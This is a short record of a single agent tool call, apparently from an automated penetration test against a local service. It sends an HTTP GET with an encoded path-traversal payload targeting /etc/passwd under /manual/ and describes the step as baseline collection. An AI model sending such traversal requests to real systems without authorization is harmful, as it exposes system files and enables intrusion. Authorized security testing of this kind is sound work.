# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 期望获取/manual/路径穿越响应状态码完成基线采集","directly_call_identifier":"manual_path_traversal_baseline","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"no","method":"GET","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32835/manual/.%2e/%2e%2e/etc/passwd"},"next_movements":[{"id":"recon_apache_version","op":"done"}]}
```

